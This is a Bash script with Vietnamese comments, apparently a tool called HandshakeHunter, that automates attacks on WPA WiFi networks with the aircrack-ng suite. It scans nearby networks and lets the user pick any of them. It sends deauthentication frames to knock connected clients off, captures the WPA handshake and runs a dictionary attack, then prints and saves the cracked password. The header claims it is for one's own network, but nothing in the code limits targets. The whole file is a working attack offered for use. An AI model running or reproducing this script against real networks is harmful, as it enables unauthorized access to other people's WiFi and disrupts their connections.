#!/usr/bin/env bash
# Copyright (c) Thanh Duy-Steve Author (@thanhduykx) - original contributions. https://github.com/thanhduykx
# =============================================================
# HandshakeHunter — săn bắt WPA handshake của WiFi nhà mình
# Quy trình:
#   1. Đưa card WiFi (Intel) vào monitor mode an toàn
#   2. Dò tìm target (nếu chưa cấu hình BSSID)
#   3. Capture beacon + chờ handshake
#   4. Deauth client (kick nó ra để nó reconnect) nếu chưa có handshake
#   5. Kiểm tra handshake bằng aircrack-ng --test (không đụng password)
#   6. Dictionary attack với wordlist — in ra mật khẩu tìm thấy
# Chạy: sudo ./scripts/hunt.sh [--no-deauth] [--skip-crack]
#   --no-deauth   : không đá client, chỉ chờ handshake tự nhiên
#   --skip-crack  : chỉ bắt handshake, không chạy dictionary attack
# =============================================================
set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
ROOT_DIR="$(cd "$SCRIPT_DIR/.." && pwd)"

# ---------- màu ----------
C_G="\033[1;32m"; C_R="\033[1;31m"; C_Y="\033[1;33m"; C_B="\033[1;36m"; C_0="\033[0m"
log()  { printf "${C_B}[*]${C_0} %s\n" "$*"; }
ok()   { printf "${C_G}[+]${C_0} %s\n" "$*"; }
warn() { printf "${C_Y}[!]${C_0} %s\n" "$*"; }
die()  { printf "${C_R}[!]${C_0} %s\n" "$*" >&2; exit 1; }

cleanup() {
  local rc=$?
  log "Dọn dẹp..."
  pkill -f "airodump-ng .*${MON_IFACE:-__none__}" 2>/dev/null || true
  if [[ -n ${MON_IFACE:-} && -d /sys/class/net/$MON_IFACE ]]; then
    airmon-ng stop "$MON_IFACE" >/dev/null 2>&1 || iw dev "$MON_IFACE" del 2>/dev/null || true
  fi
  if [[ -n ${IFACE:-} && -d /sys/class/net/$IFACE ]]; then
    ip link set "$IFACE" up 2>/dev/null || true
    # Khôi phục NetworkManager quản lý card (Intel laptop)
    systemctl is-active --quiet NetworkManager 2>/dev/null && \
      nmcli radio wifi on >/dev/null 2>&1 || true
  fi
  ok "Card đã trở về managed mode."
  exit $rc
}
trap cleanup EXIT INT TERM

# ---------- load config ----------
[[ -f "$ROOT_DIR/config.local.env" ]] && CONFIG="$ROOT_DIR/config.local.env" \
  || CONFIG="$ROOT_DIR/config.env"
set -a; source "$CONFIG"; set +a

NO_DEAUTH=false
case "${1:-}" in
  --no-deauth)  NO_DEAUTH=true ;;
  --skip-crack) export SKIP_CRACK=true ;;
esac
case "${2:-}" in
  --no-deauth)  NO_DEAUTH=true ;;
  --skip-crack) export SKIP_CRACK=true ;;
esac

[[ $EUID -eq 0 ]] || die "Chạy với sudo: sudo $0"
command -v airodump-ng >/dev/null || die "Thiếu aircrack-ng suite. Chạy ./install.sh"

MON_IFACE="${MON_IFACE:-${IFACE}mon}"
RESULTS_DIR="$ROOT_DIR/${RESULTS_DIR#./}"
mkdir -p "$RESULTS_DIR"
TS="$(date +%Y%m%d_%H%M%S)"
OUT_PREFIX="$RESULTS_DIR/hunt_${TS}"

# =============================================================
# Bước 1 — monitor mode (Intel card: phải kill các daemon giữ card)
# =============================================================
[[ -d /sys/class/net/$IFACE ]] || die "Không thấy interface '$IFACE'. Sửa IFACE trong config (iw dev để xem)."

DRIVER=$(basename "$(readlink -f "/sys/class/net/$IFACE/device/driver" 2>/dev/null)" 2>/dev/null || echo "?")
log "Interface: $IFACE (driver: $DRIVER)"

log "Tạm tắt NetworkManager/dịch vụ giữ card để vào monitor mode sạch..."
nmcli radio wifi off >/dev/null 2>&1 || true
pkill -f wpa_supplicant 2>/dev/null || true
# Không kill dhclient trên laptop — không cần, interface sắp xuống mode khác

log "Bật monitor mode: $IFACE -> $MON_IFACE"
ip link set "$IFACE" down
iw dev "$IFACE" interface add "$MON_IFACE" type monitor 2>/dev/null \
  || airmon-ng start "$IFACE" >/dev/null 2>&1 || true

if [[ ! -d /sys/class/net/$MON_IFACE ]]; then
  die "Không tạo được monitor interface. Card Intel cần firmware đúng: apt install firmware-iwlwifi (Debian) / linux-firmware (Ubuntu)."
fi
ip link set "$MON_IFACE" up
ok "Monitor mode: $MON_IFACE"

# =============================================================
# Bước 2 — dò target: dùng config, hoặc quét + chọn tương tác
# =============================================================
if [[ -z $TARGET_BSSID || -z $TARGET_CHANNEL ]]; then
  log "Quét các mạng WiFi xung quanh (15 giây)..."
  airodump-ng "$MON_IFACE" -w "$OUT_PREFIX_scan" --write-interval 1 >/dev/null 2>&1 &
  SCAN_PID=$!
  sleep 15
  kill $SCAN_PID 2>/dev/null || true
  wait $SCAN_PID 2>/dev/null || true

  CSV="${OUT_PREFIX_scan}-01.csv"
  [[ -f $CSV ]] || die "Không tạo được file quét. Thử lại hoặc điền TARGET_BSSID/CHANNEL vào config."

  # Gom danh sách AP: BSSID | Channel | Power | ESSID
  # CSV của airodump-ng có 13 hoặc 15 cột tùy phiên bản (Cipher/Auth thêm vào giữa),
  # nên xác định vị trí cột Power theo NF; ESSID luôn ở sát cuối (trước cột Key).
  mapfile -t APS < <(awk -F, '
    NR>1 && $1!="BSSID" && $1!="" && $4!="" {
      pow = (NF>=14 ? $9 : $7)
      essid = $(NF-1); gsub(/^ +| +$/, "", essid)
      if (essid=="") essid="(ẩn)"
      print $1"|"sprintf("%d",$4)"|"sprintf("%d",pow)"|"essid
    }' "$CSV")

  # Đếm client của mỗi AP (dòng Station: $1=MAC client, $6=BSSID AP gắn với)
  declare -A CLIENTS=()
  in_station=false
  while IFS=, read -r -a f; do
    if [[ ${f[0]} == "Station MAC"* ]]; then in_station=true; continue; fi
    if $in_station && [[ -n ${f[0]} && -n ${f[5]} ]]; then
      CLIENTS[${f[5]}]=$(( ${CLIENTS[${f[5]}]:-0} + 1 ))
    fi
  done < <(tr -d '\r' < "$CSV")

  # Lọc theo ESSID nếu cấu hình, còn không hiện menu chọn
  echo
  printf "${C_G}%-4s %-4s %-6s %-9s %-8s %s${C_0}\n" "#" "CH" "PWR" "CLIENTS" "BSSID" "ESSID"
  SELECTED=0
  for i in "${!APS[@]}"; do
    IFS='|' read -r bssid ch pow essid <<< "${APS[$i]}"
    ncl=${CLIENTS[$bssid]:-0}
    [[ -n $TARGET_ESSID && "$essid" != "$TARGET_ESSID" ]] && continue
    printf "${C_B}%-4s${C_0} %-4s %-6s ${C_Y}%-9s${C_0} %-8s %s\n" \
      "$((i+1))" "$ch" "$pow" "$ncl" "$bssid" "$essid"
    ((SELECTED++))
  done

  if [[ $SELECTED -eq 0 ]]; then
    die "Không tìm thấy mạng nào (hoặc ESSID '$TARGET_ESSID' không có). Thử quét lại."
  fi

  if [[ -z $TARGET_BSSID ]]; then
    # Tương tác: chọn target
    printf "%s" "Chọn mạng cần săn (số 1-$SELECTED): "
    read -r CHOICE
    [[ "$CHOICE" =~ ^[0-9]+$ ]] || die "Lựa chọn không hợp lệ."
    # map số chọn về đúng phần tử APS (bỏ qua phần tử bị lọc)
    MAPPED=()
    for i in "${!APS[@]}"; do
      IFS='|' read -r bssid ch pow essid <<< "${APS[$i]}"
      [[ -n $TARGET_ESSID && "$essid" != "$TARGET_ESSID" ]] && continue
      MAPPED+=("$i")
    done
    idx=${MAPPED[$((CHOICE-1))]}
    IFS='|' read -r TARGET_BSSID TARGET_CHANNEL _ TARGET_ESSID <<< "${APS[$idx]}"
  else
    # TARGET_BSSID đã cấu hình, chỉ cần tìm channel tương ứng
    for i in "${!APS[@]}"; do
      IFS='|' read -r bssid ch pow essid <<< "${APS[$i]}"
      [[ "$bssid" == "$TARGET_BSSID" ]] && TARGET_CHANNEL="$ch" && TARGET_ESSID="$essid" && break
    done
    [[ -n $TARGET_CHANNEL ]] || die "BSSID $TARGET_BSSID không xuất hiện trong lần quét này."
  fi
  rm -f "$OUT_PREFIX_scan"-*.csv "$OUT_PREFIX_scan"-*.kismet* "$OUT_PREFIX_scan"-*.log.csv 2>/dev/null || true
fi

ok "Target: ESSID='$TARGET_ESSID'  BSSID=$TARGET_BSSID  ch=$TARGET_CHANNEL"

# =============================================================
# Bước 3 + 4 — capture + deauth loop
# =============================================================
log "Bắt đầu capture trên channel $TARGET_CHANNEL (file prefix: $OUT_PREFIX)..."
airodump-ng "$MON_IFACE" \
  --channel "$TARGET_CHANNEL" \
  --bssid "$TARGET_BSSID" \
  --write "$OUT_PREFIX" \
  --write-interval 1 \
  --output-format csv \
  >/dev/null 2>&1 &
CAP_PID=$!

has_handshake() {
  # Kiểm tra có EAPOL trong capture hay chưa.
  # Ưu tiên tcpdump (nhanh); fallback: aircrack-ng với wordlist 1 dòng
  # (nếu có handshake nó sẽ chạy bình thường, nếu không nó báo "No valid WPA handshakes").
  local cap="$1"
  if command -v tcpdump >/dev/null; then
    tcpdump -r "$cap" 2>/dev/null | grep -qi "EAPOL" && return 0
    # tcpdump trên một số bản build không ghi chữ EAPOL -> fallback bên dưới
  fi
  local tmpwl
  tmpwl=$(mktemp)
  echo "handshake-test" > "$tmpwl"
  aircrack-ng "$cap" -w "$tmpwl" -b "$TARGET_BSSID" 2>&1 | grep -qviE "No valid WPA handshakes found"
  local rc=$?
  rm -f "$tmpwl"
  return $rc
}

ROUND=0
CAPTURED=false
DEADLINE=$(( $(date +%s) + HANDSHAKE_TIMEOUT ))

log "Chờ handshake tối đa $HANDSHAKE_TIMEOUT giây mỗi vòng, tối đa $MAX_DEAUTH_ROUNDS vòng deauth..."
while true; do
  sleep 2
  # tìm file cap mới nhất
  CAP=$(ls -t "$OUT_PREFIX"-*.cap 2>/dev/null | head -1 || true)
  if [[ -n $CAP ]] && has_handshake "$CAP"; then
    CAPTURED=true
    ok "Có handshake rồi! File: $CAP"
    break
  fi

  # hết thời gian vòng này?
  if [[ $(date +%s) -ge $DEADLINE ]]; then
    ROUND=$((ROUND+1))
    if $NO_DEAUTH; then
      warn "Vòng $ROUND/$MAX_DEAUTH_ROUNDS hết hạn, --no-deauth nên không đá client."
    elif [[ $ROUND -gt $MAX_DEAUTH_ROUNDS ]]; then
      warn "Hết $MAX_DEAUTH_ROUNDS vòng deauth vẫn chưa thấy handshake."
      break
    else
      warn "Chưa có handshake — vòng $ROUND/$MAX_DEAUTH_ROUNDS: deauth $DEAUTH_COUNT gói..."
      # Lấy danh sách client đang connect (dòng Station: $1=MAC client, $6=BSSID AP)
      CLIENTS=$(awk -F, '
        $1=="Station MAC" {ins=1; next}
        ins && $1!="" && $6!="" {gsub(/^ +| +$/,"",$1); print $1}
      ' "$(ls -t "$OUT_PREFIX"-*.csv 2>/dev/null | head -1)" 2>/dev/null | head -5 || true)
      if [[ -z $CLIENTS ]]; then
        warn "Không thấy client nào connect. Broadcast deauth (mọi client)..."
        aireplay-ng --deauth "$DEAUTH_COUNT" -a "$TARGET_BSSID" \
          --source "$DEAUTH_SRC_MAC" "$MON_IFACE" >/dev/null 2>&1 || true
      else
        for CL in $CLIENTS; do
          log "  deauth client $CL"
          aireplay-ng --deauth "$DEAUTH_COUNT" -a "$TARGET_BSSID" -c "$CL" \
            --source "$DEAUTH_SRC_MAC" "$MON_IFACE" >/dev/null 2>&1 || true
        done
      fi
      ok "Đã đá. Client sẽ reconnect (thường 3-15s) — chờ EAPOL..."
    fi
    DEADLINE=$(( $(date +%s) + HANDSHAKE_TIMEOUT ))
  fi
done

kill $CAP_PID 2>/dev/null || true
wait $CAP_PID 2>/dev/null || true

CAP=$(ls -t "$OUT_PREFIX"-*.cap 2>/dev/null | head -1 || true)
if ! $CAPTURED || [[ -z $CAP ]]; then
  die "Không bắt được handshake. Gợi ý:
  1. Giảm khoảng cách tới router (tín hiệu yếu -> mất packet)
  2. Client không tự reconnect -> tăng DEAUTH_COUNT hoặc đợi lâu hơn
  3. Router chỉ có WPA3 -> handshake SAE, aircrack vẫn bắt được nhưng cần PMKID/captures khác
  4. Thử chạy không --no-deauth, hoặc để client khác (điện thoại) connect trước"
fi

# =============================================================
# Bước 5 — xác nhận handshake + ghi metadata
# =============================================================
log "Xác nhận handshake bằng aircrack-ng (test không dùng password)..."
TMPWL=$(mktemp); echo "handshake-test" > "$TMPWL"
TEST_OUT=$(aircrack-ng "$CAP" -w "$TMPWL" -b "$TARGET_BSSID" 2>&1 || true)
rm -f "$TMPWL"
echo "$TEST_OUT" | grep -qiE "KEY (FOUND|NOT FOUND)" \
  && ok "Handshake xác nhận với BSSID $TARGET_BSSID" \
  || warn "aircrack không xác nhận được handshake — xem file cap thủ công"

# Metadata để analyze.py dùng
cat > "$RESULTS_DIR/${TS}_meta.txt" <<EOF
essid=$TARGET_ESSID
bssid=$TARGET_BSSID
channel=$TARGET_CHANNEL
cap=$CAP
date=$(date -Iseconds)
EOF

# =============================================================
# Bước 6 — dictionary attack: dò mật khẩu đối phương
# =============================================================
if [[ ${SKIP_CRACK:-false} == true ]]; then
  ok "Bỏ qua dictionary attack (--skip-crack). File cap: $CAP"
else
  WL="$WORDLIST"
  if [[ ! -f $WL ]]; then
    warn "Wordlist không tồn tại: $WL — bỏ qua crack. Chạy: aircrack-ng '$CAP' -w <wordlist> -b $TARGET_BSSID"
  else
    log "Dò mật khẩu bằng dictionary: $WL ($(wc -l < "$WL") dòng)"
    echo
    CRACK_OUT=$(aircrack-ng "$CAP" -w "$WL" -b "$TARGET_BSSID" 2>&1 | tail -n 12) || true
    echo "$CRACK_OUT"
    echo
    if grep -q "KEY FOUND" <<< "$CRACK_OUT"; then
      KEY=$(grep -oP '(?<=KEY FOUND! \[ ).*(?=\ \])' <<< "$CRACK_OUT" | head -1)
      ok "════════════════════════════════════════════"
      ok "  MẬT KHẨU của '$TARGET_ESSID': $KEY"
      ok "════════════════════════════════════════════"
      echo "$KEY" >> "$RESULTS_DIR/cracked_passwords.txt"
      # Lưu thông tin đầy đủ
      {
        echo "essid=$TARGET_ESSID"
        echo "bssid=$TARGET_BSSID"
        echo "password=$KEY"
        echo "time=$(date -Iseconds)"
        echo "---"
      } >> "$RESULTS_DIR/cracked_passwords_full.txt"
      ok "Đã lưu vào $RESULTS_DIR/cracked_passwords.txt"
      ok "Phân tích độ mạnh:  python3 scripts/analyze.py --password '<mật khẩu>'"
    else
      warn "Không tìm thấy mật khẩu trong wordlist này."
      warn "Mật khẩu ngoài $WL — thử wordlist lớn hơn (e.g. /usr/share/wordlists/wifite/) hoặc brute-force hashcat -m 22000."
      warn "File cap vẫn còn: $CAP"
    fi
  fi
fi

ok "HOÀN TẤT."
